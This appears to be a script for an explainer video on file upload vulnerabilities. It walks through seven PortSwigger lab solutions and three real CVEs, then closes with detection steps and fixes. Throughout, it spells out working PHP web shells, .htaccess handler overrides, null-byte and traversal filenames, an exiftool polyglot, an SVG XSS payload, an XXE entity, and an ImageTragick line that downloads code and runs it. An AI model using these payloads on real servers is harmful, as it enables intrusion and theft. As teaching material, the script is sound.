# File Upload Vulnerabilities — Explainer Video Script

<!--
SOURCES (fetched 2026-12-08; every CVE, date, quote and lab mechanic below traces to one of these)
PortSwigger Web Security Academy, topic page: https://portswigger.net/web-security/file-upload
  (multipart part headers, blacklist/obfuscation list, .htaccess mapping, PUT example, prevention list)
PortSwigger labs (all 7 fetched, solutions used for exact payloads and server responses):
  /web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload
  /web-security/file-upload/lab-file-upload-web-shell-upload-via-content-type-restriction-bypass
  /web-security/file-upload/lab-file-upload-web-shell-upload-via-path-traversal
  /web-security/file-upload/lab-file-upload-web-shell-upload-via-extension-blacklist-bypass
  /web-security/file-upload/lab-file-upload-web-shell-upload-via-obfuscated-file-extension
  /web-security/file-upload/lab-file-upload-remote-code-execution-via-polyglot-web-shell-upload
  /web-security/file-upload/lab-file-upload-web-shell-upload-via-race-condition
CVE-2020-25213: https://nvd.nist.gov/vuln/detail/cve-2020-25213 (NVD page fetched; CISA KEV listing)
  plus retrieved pages: Wordfence blog 2020-09-01 "700,000 WordPress users affected"; Tenable 2020-09-02
  (450,000 attempts blocked, CVSS 10.0, fixed in 6.9); Unit 42 2021-02-05 (k.php webshell -> Kinsing miner)
CVE-2016-3714 ImageTragick: https://blog.cloudflare.com/inside-imagetragick-the-real-payloads-being-used-to-hack-websites-2/
  (Cloudflare, 2016-05-09, active exploitation + real payloads); https://imagetragick.com/ (disclosure 2016-05-03,
  MVG/SVG exploit, delegates, policy.xml mitigation); NVD CVE-2016-3714 (fixed 6.9.3-10 / 7.0.1-1)
CVE-2018-9206: NVD record (published 2018-10-11, CVSS 9.8, blueimp <= 9.22.0); Rapid7 Metasploit module
  notes "exploited in the wild since at least 2015"
NOT CLAIMED / NOT VERIFIED: no specific victim company was confirmed for ImageTragick (Cloudflare explicitly
  says it did not know of a successful compromise at publication). 700,000 is the plugin install count, not a
  count of compromised sites. The race-condition lab's real-world window is described qualitatively only.
Lab secrets are per-instance; the hex strings shown are stage stand-ins. Payloads, directives, and the quoted
  error and response strings are taken from the lab pages; boundary values, sample image names and timeline
  numbers are stage facsimiles.
-->

## Production notes

- **Runtime target:** 8:48 (within 8:00–9:00; roughly 1,305 spoken words at 152 words per minute plus two 6-second quiz holds).
- **Visual style:** Dark theme, palette owned by the visual designer. 2D flat vector diagrams, raw multipart request inspectors, browser file-picker and avatar-preview panels, Repeater request/response pairs, Apache and PHP configuration snippets, filesystem trees, and full-frame quiz cards. No live action, no camera moves a canvas cannot do.
- **Layout zones:**
  - `FULL`: full-frame pipeline diagram, real-world disclosure columns, verification checklist, or recap.
  - `L/R SPLIT`: left holds the browser or Burp request, right holds the server response, the validation code, or the filesystem path that results.
  - `LOWER THIRD`: one pinned invariant or boundary statement along the bottom strip.
  - `QUIZ CARD`: full-frame multiple choice, question, 3 numbered options, 6-second hold, reveal.
- **Recurring diagram asset:** **The Upload Pipeline**, six nodes built in Part 1 and re-lit in every later part: `[multipart POST] -> [filename] -> [extension check] -> [Content-Type check] -> [content check] -> [stored path -> GET executes]`. Each lab gets a marker on the exact node it defeats.
- **PortSwigger lab walkthrough:** *Remote code execution via web shell upload* (lab one of the seven-lab File Upload Vulnerabilities track), plus short Repeater steps from labs two through seven.

## Part 1 — Cold open, real-world impact, and the upload pipeline (0:00–1:56)

**[0:00–0:27] FULL — Cold open: an avatar that prints Carlos's secret**
VISUAL: Six panels. Top-left the `PortSwigger` `WEB SECURITY ACADEMY` card (`APPRENTICE`): `Lab: Remote code execution via web shell upload`, `This lab contains a vulnerable image upload function. It doesn't perform any validation on the files users upload before storing them on the server's filesystem.`, `wiener:peter`. Top-right the blog `My account` page with `Avatar` and `Choose file` showing `exploit.php`. Middle-left `POST /my-account/avatar` (`http`): `Content-Disposition: form-data; name="avatar"; filename="exploit.php"`, `Content-Type: application/x-php`. Middle-right the shell file: `<?php echo file_get_contents('/home/carlos/secret'); ?>`. Bottom-left `GET /files/avatars/exploit.php` (`http`): `HTTP/1.1 200 OK`, `Content-Type: text/html`, `SECRET: 7c1e9a...`. Bottom-right `LAB SOLVED` stamp.
DIRECTION: Upload panel resolves first, the POST body slides under it, the shell code appears, then the GET fires and the secret string types out in the response body.
DIALOGUE: "Here is an avatar upload on a blog, and the file is named exploit dot p h p. Open slash files slash avatars slash exploit dot p h p and the server runs the code inside and prints Carlos's secret. No plugin, no database trick, just a file sitting where the web server executes. That is PortSwigger's first file upload lab, and the whole class in one request."

**[0:27–1:11] FULL — Real-world impact: WordPress File Manager, ImageTragick, jQuery File Upload**
VISUAL: Three columns, each a real page above its chain. Wordfence: `Wordfence`, `1 September 2020`, `700,000 WordPress Users Affected by Zero-Day Vulnerability in File Manager Plugin`, `CVE-2020-25213`, `CVSS 10.0`, `Fixed in 6.9`; below, `POST /wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php`, `-> upload k.php`, `GET /wp-content/plugins/wp-file-manager/lib/files/k.php?cmd=...`, `-> Kinsing cryptominer`, `over 450,000 exploit attempts blocked`. ImageTragick: `ImageMagick Is On Fire`, `3 May 2016`, `CVE-2016-3714`, `fill 'url(https://example.com/image.jpg";|wget http://example.com/x.py -o /tmp/x.py && python /tmp/x.py)'`, `ImageMagick 6.9.3-9`, `Cloudflare, 9 May 2016: actively used by hackers`. jQuery: `11 October 2018`, `CVE-2018-9206`, `Blueimp jQuery-File-Upload <= 9.22.0`, `Unauthenticated arbitrary file upload`, `CVSS 9.8`, `exploited in the wild since at least 2015`.
DIRECTION: Three columns land top-down in date order, each headline then its quoted line then its attack chain; the dates stamp on their own column as narration names them.
DIALOGUE: "Three real cases show the same seam. In September two thousand twenty, CVE two thousand twenty, twenty-five two one three hit the WordPress File Manager plugin, installed on over seven hundred thousand sites. Attackers uploaded a shell through connector dot minimal dot p h p, Wordfence blocked over four hundred fifty thousand attempts, and Unit 42 watched Kinsing cryptominers land. In May two thousand sixteen, ImageTragick, CVE two thousand sixteen, thirty-seven fourteen, let an uploaded image run shell commands through ImageMagick delegates, with live payloads logged at Cloudflare within days. In October two thousand eighteen, CVE two thousand eighteen, ninety-two zero six in blueimp jQuery File Upload allowed unauthenticated uploads."

**[1:11–1:39] L/R SPLIT — Building The Upload Pipeline and the mailroom label**
VISUAL: Across the top rail, six connected nodes assemble the recurring diagram `The Upload Pipeline`: `[multipart POST] -> [filename] -> [extension check] -> [Content-Type check] -> [content check] -> [stored path -> GET executes]`. Left panel: a courier handing over a parcel whose label reads `FRAGILE, PHOTOS` while the box itself is stamped `EXECUTABLE`. Right panel: the same avatar form, `POST /my-account/avatar`, `filename="24.jpg"`, `Content-Type: image/jpeg`, then `GET /files/avatars/24.jpg` returning `200 OK image/jpeg`.
DIRECTION: Build the six nodes left to right and pin them across the top; light the label-versus-contents mismatch on the left as the extension and MIME checkpoints pulse.
DIALOGUE: "Model every upload as one pipeline with six checkpoints. The browser posts a multipart form, each part carries a filename, the server may check the extension, then the part Content-Type, then the actual bytes, then it stores the file, and a later GET decides whether to serve or execute it. Think of a mailroom that reads the label instead of opening the parcel. Every lab here breaks one checkpoint."

**[1:39–1:56] LOWER THIRD — Execution is a placement decision**
VISUAL: A filesystem tree: `/var/www/html/` containing `index.php`, `files/avatars/24.jpg`, `files/avatars/exploit.php`. Beside it Apache config lines `LoadModule php_module modules/libphp.so`, `AddHandler application/x-httpd-php .php`. Arrow from `exploit.php` to `GET /files/avatars/exploit.php -> 200 OK` with a red `EXECUTED` badge. Lower-third strip: `The upload directory's handler mapping decides whether a stored file is data or code`.
DIRECTION: Tree draws, the handler lines highlight `.php`, then the GET arrow fires and the badge lands.
DIALOGUE: "The dangerous default is placement. Apache maps dot p h p to its PHP module, so any dot p h p file inside the web root executes when requested. Saving uploads into slash files slash avatars only helps if that directory disables execution."

## Part 2 — Multipart anatomy and the first two labs (1:56–3:51)

**[1:56–2:24] L/R SPLIT — Reading a multipart body like the server does**
VISUAL: Left panel raw request: `POST /my-account/avatar HTTP/1.1`, `Content-Type: multipart/form-data; boundary=---------------------------9051914041544843365987625`, `-----------------------------9051914041544843365987625`, `Content-Disposition: form-data; name="avatar"; filename="24.jpg"`, `Content-Type: image/jpeg`, `ÿØÿà..JFIF`, `-----------------------------9051914041544843365987625--`. Right panel annotated: `boundary splits parts`, `filename = server-side path`, `part Content-Type = client-written string`, `body = raw bytes`. Below, response `The file avatars/24.jpg has been uploaded.` and `GET /files/avatars/24.jpg -> 200 OK`.
DIRECTION: Each annotation connector drops onto its header line in order, then the response confirms the stored path and the GET shows the same bytes coming back.
DIALOGUE: "Open the avatar form with a proxy running. The request is POST slash my account slash avatar with a boundary, and each part carries Content-Disposition with a name and a filename, its own Content-Type, then the bytes. The response names the stored path, and your profile fetches it with GET slash files slash avatars slash twenty-four dot jpg. Both the filename and that header are written by the client."

**[2:24–2:57] L/R SPLIT — Walkthrough: Remote code execution via web shell upload**
VISUAL: The `PortSwigger` card (`APPRENTICE`) for `Lab: Remote code execution via web shell upload`, `To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file /home/carlos/secret.` Left: `proxy · HTTP history` rows `POST /my-account/avatar -> 200`, `GET /files/avatars/24.jpg -> 200`; then `Repeater` request changed to `GET /files/avatars/24.jpg` and a second tab `GET /files/avatars/exploit.php`. Right: `exploit.php` payload `<?php echo file_get_contents('/home/carlos/secret'); ?>`, then `HTTP/1.1 200 OK`, body `SECRET: 7c1e9a...`, then `Submit solution -> LAB SOLVED`.
DIRECTION: Card, proxy rows, shell payload, upload, path swap in Repeater, response body, solved banner, in that order with each step highlighted before the next appears.
DIALOGUE: "Lab one is Remote code execution via web shell upload. Upload a normal image, find its GET in proxy history, and send it to Repeater. Create exploit dot p h p with an echo of file underscore get underscore contents of slash home slash carlos slash secret. Upload it as your avatar and the response confirms success, because nothing validated it. Change the Repeater path to slash files slash avatars slash exploit dot p h p and send. The body is Carlos's secret."

**[2:57–3:23] L/R SPLIT — Lab two: the MIME check reads a client header**
VISUAL: `Lab: Web shell upload via Content-Type restriction bypass`, `it attempts to prevent users from uploading unexpected file types, but relies on checking user-controllable input to verify this.` Left: `POST /my-account/avatar` with `Content-Disposition: form-data; name="avatar"; filename="exploit.php"`, `Content-Type: application/x-php` -> response `You are only allowed to upload files with the MIME type image/jpeg or image/png`. Right: same request with `Content-Type: image/jpeg` -> `200`, `The file avatars/exploit.php has been uploaded.`, then `GET /files/avatars/exploit.php -> 200` with the secret.
DIRECTION: The error string holds, then the single header edits in place, the request re-fires, and the GET returns the secret.
DIALOGUE: "Lab two adds one control. Upload the same script and the server answers that only image slash jpeg or image slash png are allowed. That check reads the per-part Content-Type header, which the client writes. In Repeater change that header to image slash jpeg, keep the dot p h p filename, and send. The server validated a string the attacker chose, not the file."

**[3:23–3:51] QUIZ CARD — Quiz 1: Where the MIME check actually reads from**
VISUAL: Full-frame quiz card. Question: `An upload endpoint rejects your shell with "only image/jpeg or image/png allowed", and the filename is accepted unchanged. Where do you make the change?` Options: `1) Rename the file to shell.jpg and upload again`, `2) Rewrite the Content-Type header inside the multipart part`, `3) Add an Accept: image/jpeg header to the request`.
DIRECTION: Hold 2 seconds on the prompt, slide options 1, 2, 3 in together, run a 6-second radial countdown, then dim 1 and 3 and lock a checkmark on option 2.
DIALOGUE: "Quick check. An endpoint rejects your shell with only image slash jpeg or image slash png allowed, and your filename passes untouched. Where do you change it? One, rename the file to shell dot jpg. Two, rewrite the Content-Type header inside the multipart part. Three, add an Accept header. Take six seconds. Option two."

## Part 3 — Path traversal, blacklists, obfuscation, polyglots (3:51–5:56)

**[3:51–4:25] L/R SPLIT — Lab three: traversal in the filename escapes the no-execute directory**
VISUAL: `Lab: Web shell upload via path traversal`, `The server is configured to prevent execution of user-supplied files, but this restriction can be bypassed by exploiting a secondary vulnerability.` Filesystem tree `/var/www/html/files/` with `avatars/` (execution disabled by configuration) and `exploit.php` at `files/` level. Three request states: `filename="../exploit.php"` -> `The file avatars/exploit.php has been uploaded.`; `filename="..%2fexploit.php"` -> `The file avatars/../exploit.php has been uploaded.`; `GET /files/avatars/..%2fexploit.php` and `GET /files/exploit.php` -> `200`, secret in body.
DIRECTION: Tree draws with avatars marked no-execute, the stripped traversal shows as a crossed-out hop, the encoded hop lands, the file icon moves up one directory, and the GET resolves from `/files`.
DIALOGUE: "Lab three blocks execution in the avatar directory, not uploads, so the shell returns as plain text. Change the filename to dot dot slash exploit dot p h p and the response says avatars slash exploit dot p h p, because the server stripped the traversal. Encode the slash: dot dot percent two f exploit dot p h p. Now it reports avatars slash dot dot slash exploit dot p h p, and the file lands in slash files, one level above avatars, where PHP still executes."

**[4:25–4:53] L/R SPLIT — Lab four: a blacklist that accepts a new handler mapping**
VISUAL: `Lab: Web shell upload via extension blacklist bypass`, `Certain file extensions are blacklisted, but this defense can be bypassed due to a fundamental flaw in the configuration of this blacklist.` Response headers `Server: Apache`, `X-Powered-By: PHP`. Left: upload `.htaccess` with `Content-Type: text/plain` containing `AddType application/x-httpd-php .l33t`. Right: `.htaccess` landing in `/files/avatars/`, then `filename="exploit.l33t"` -> `200`, then `GET /files/avatars/exploit.l33t` -> `200` with the secret.
DIRECTION: The Apache banner highlights, the `.htaccess` file slides into the directory, the directive line glows, then the `.l33t` upload and fetch execute in sequence.
DIALOGUE: "Lab four blacklists the dot p h p extension. The response headers say Apache. Upload a file named dot h t access with Content-Type text slash plain, containing AddType application slash x dash httpd dash php dot l33t. That directive tells mod underscore p h p to execute dot l33t files. Then upload exploit dot l33t and fetch it. You did not beat the blacklist, you rewrote the mapping."

**[4:53–5:24] L/R SPLIT — Lab five: obfuscating the extension past a string filter**
VISUAL: `Lab: Web shell upload via obfuscated file extension`, `Certain file extensions are blacklisted, but this defense can be bypassed using a classic obfuscation technique.` A filename table with four probes: `exploit.php%00.jpg -> stored as exploit.php`, `exploit.pHp -> case-sensitive check misses`, `exploit.php.jpg -> first-extension parser`, `exploit.php. -> trailing dot stripped`, plus `exploit%2Ephp`, `exploit.asp;.jpg`. Request: `Content-Disposition: form-data; name="avatar"; filename="exploit.php%00.jpg"` -> `The file avatars/exploit.php has been uploaded.` then `GET /files/avatars/exploit.php`.
DIRECTION: Table rows light one at a time as candidates, the null-byte row locks in, the upload response shows the truncated name, and the GET executes.
DIALOGUE: "Lab five filters the filename string, so use an encoding mismatch. Send filename exploit dot p h p percent zero zero dot jpg. Validation sees a dot jpg suffix and allows it; the filesystem truncates at the null byte, and the response calls the file exploit dot p h p. PortSwigger's list adds exploit dot p capital H p for case-sensitive checks, exploit dot p h p dot jpg for first-extension parsers, and a trailing dot."

**[5:24–5:56] L/R SPLIT — Lab six: a polyglot that is genuinely both formats**
VISUAL: `Lab: Remote code execution via polyglot web shell upload`, `Although it checks the contents of the file to verify that it is a genuine image, it is still possible to upload and execute server-side code.` Terminal: `exiftool -Comment="<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>" input.jpg -o polyglot.php`. Left: hex preview of `polyglot.php` with `FF D8 FF E0` JPEG magic bytes and the comment payload embedded. Right: `getimagesize() -> 640x480 image/jpeg`, then `GET /files/avatars/polyglot.php -> 200`, body search hits `START 2B2tlPyJQfJDynyKME5D02Cw0ouydMpZ END`.
DIRECTION: Terminal command builds the file, hex preview highlights magic bytes then the payload, the content check passes, and the GET response scrolls to the START and END markers.
DIALOGUE: "Lab six checks contents, so make a file that is genuinely both. ExifTool writes your PHP into a JPEG's comment field and saves it as polyglot dot p h p. The image library reads valid JPEG magic bytes and passes it. PHP then scans the whole file for an opening tag and executes the comment. Fetch it and the response shows START, Carlos's secret, END. Content sniffing proves the file is an image, not that it is only an image."

## Part 4 — Race conditions, and uploads that do not need code execution (5:56–7:23)

**[5:56–6:23] L/R SPLIT — Lab seven: validated after it is already reachable**
VISUAL: `Lab: Web shell upload via race condition` (`EXPERT`), `Although it performs robust validation on any files that are uploaded, it is possible to bypass this validation entirely by exploiting a race condition.` Code panel: `$target_file = $target_dir . $_FILES["avatar"]["name"];`, `move_uploaded_file($_FILES["avatar"]["tmp_name"], $target_file);`, `if (checkViruses($target_file) && checkFileType($target_file)) {`, `} else { unlink($target_file); }`, `http_response_code(403);`. Timeline: `move`, `file reachable`, `virus and type checks`, `unlink on failure`. Turbo Intruder: `table.add(<YOUR-POST-REQUEST>)` then five `GET /files/avatars/exploit.php`, results `200 200 403 403 403`.
DIRECTION: Code lines highlight in execution order, the timeline bar shows the open window, the POST fires, five GETs land, and two of them flash 200 with the secret before the 403s.
DIALOGUE: "Lab seven validates properly, but in the wrong order. The source moves your upload into avatars first, runs the virus and type checks second, and unlinks on failure. In that gap the file exists and executes. Turbo Intruder sends one POST with exploit dot p h p, then five GETs for the same path. Some land after the move and before the unlink, returning two hundred with the secret."

**[6:23–6:54] L/R SPLIT — When you cannot execute code: stored XSS, XXE, overwrites, PUT**
VISUAL: Four tiles. Tile 1 `SVG upload -> stored XSS`: `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>` served from `https://LAB-ID.web-security-academy.net/files/avatars/logo.svg`. Tile 2 `document upload -> XXE`: `<!ENTITY xxe SYSTEM "file:///etc/passwd">` inside a `.docx` parsed server-side. Tile 3 `filename overwrite`: `filename="../../config.php"` over an existing path. Tile 4 `PUT method` (`http`): `PUT /images/exploit.php HTTP/1.1`, `Content-Type: application/x-httpd-php`, `Content-Length: 49`, `<?php echo file_get_contents('/path/to/file'); ?>` -> `file stored, no form needed`.
DIRECTION: Four tiles snap in as a 2x2 grid, each header bar landing before its code block; the PUT tile ends with the 201 and the stored path.
DIALOGUE: "Not every upload needs code execution. An uploaded SVG or HTML file served from your domain runs script in your origin, which is stored XSS. An uploaded Word or Excel file the server parses can carry XXE. A filename that climbs out of the upload directory can overwrite configuration. And PUT works when WebDAV is misconfigured: PUT slash images slash exploit dot p h p with Content-Type application slash x dash httpd dash php writes the file directly."

**[6:54–7:23] QUIZ CARD — Quiz 2: What survives a re-encode**
VISUAL: Full-frame quiz card. Question: `Your endpoint re-encodes every uploaded image, stores the output under a random name, and the storage directory has execution disabled. Which attack still works?` Options: `1) A polyglot PHP/JPEG file`, `2) SVG containing script, if the re-encode path is skipped for SVG`, `3) A .htaccess override`.
DIRECTION: Hold 2 seconds, slide in three options, 6-second countdown, dim 1 and 3, checkmark on option 2.
DIALOGUE: "Second check. Your endpoint re-encodes every image, renames it randomly, and stores it where execution is disabled. Which attack still works? One, a polyglot PHP JPEG. Two, an SVG containing script, if the re-encode is skipped for SVG. Three, a dot h t access override. Six seconds. Option two, the exception path is the bug."

## Part 5 — Detection and the fix (7:23–8:23)

**[7:23–7:54] L/R SPLIT — Four upload probes that map to the pipeline**
VISUAL: Left panel four numbered passes: `1. Baseline: upload a real image, note stored path and whether it executes`, `2. Extension: replay same bytes as .php, .phtml, .php5, .l33t, .pHp`, `3. Headers and names: rewrite part Content-Type, try %00, .php.jpg, ../`, `4. Timing: request the file in parallel with the POST to catch a validation window`. Right panel connects each pass to its node on `The Upload Pipeline`: `stored path`, `extension check`, `Content-Type check and filename`, `content check`.
DIRECTION: Four rows reveal top to bottom while connector lines illuminate their target nodes on the pinned pipeline.
DIALOGUE: "Test uploads in four passes. One, send a benign image and record the stored path and whether it executes. Two, replay the same bytes as dot p h p, dot p h t m l, dot p h p five, dot l33t, and dot p capital H p. Three, rewrite the part Content-Type and try a null byte, a double extension, dot dot slash. Four, request the file in parallel with the POST to catch a validation window."

**[7:54–8:23] FULL — Upload verification checklist and the fix**
VISUAL: Split full-frame card. Left `Verification checklist` four unticked rows: `1. Prove the stored file executes, not just that it uploaded`, `2. Test extension, MIME header, and content checks separately`, `3. Map the exact filesystem path before claiming traversal`, `4. Confirm race windows with a script, never by hand`. Right `Fix`: `Allowlist extensions, never blacklist`, `Generate a random server-side filename`, `Store outside the web root or disable handlers there`, `Validate magic bytes and re-encode images`, `Strip / \ .. from names`, `No unauthenticated PUT`.
DIRECTION: Checklist rows tick one by one; then the fix column slides in and its six items highlight as a block.
DIALOGUE: "Before reporting, verify four things: that the stored file executes, that extension, header, and content checks fail separately, the exact filesystem path you reached, and any race window with a script. The fix is placement and naming. Allowlist extensions, generate a random server-side filename, store outside the web root or disable handlers there, validate magic bytes, re-encode images, reject slash and dot dot in names, and never expose an unauthenticated PUT."

## Part 6 — Recap (8:23–8:48)

**[8:23–8:48] FULL — Recap: one pipeline, six checkpoints**
VISUAL: Full-frame return of `The Upload Pipeline` with all seven lab markers cleared and four callouts beneath: `1. Filename and Content-Type are client input`, `2. Traversal moves the file out of the safe directory`, `3. Blacklists lose to .htaccess, null bytes, and polyglots`, `4. Execution is decided by the handler, not the upload`.
DIRECTION: Each node lights left to right, shield icons lock onto every arrow, callouts land in sequence, hold 3 seconds, cut to end card.
DIALOGUE: "Hold The Upload Pipeline in mind and every upload flaw lands on one checkpoint. The filename and the part Content-Type are client input. Traversal moves a stored file out of the directory that disables execution. Blacklists lose to a dot h t access mapping, a null byte, or a real polyglot. Execution is decided by the server's handler, not the upload."
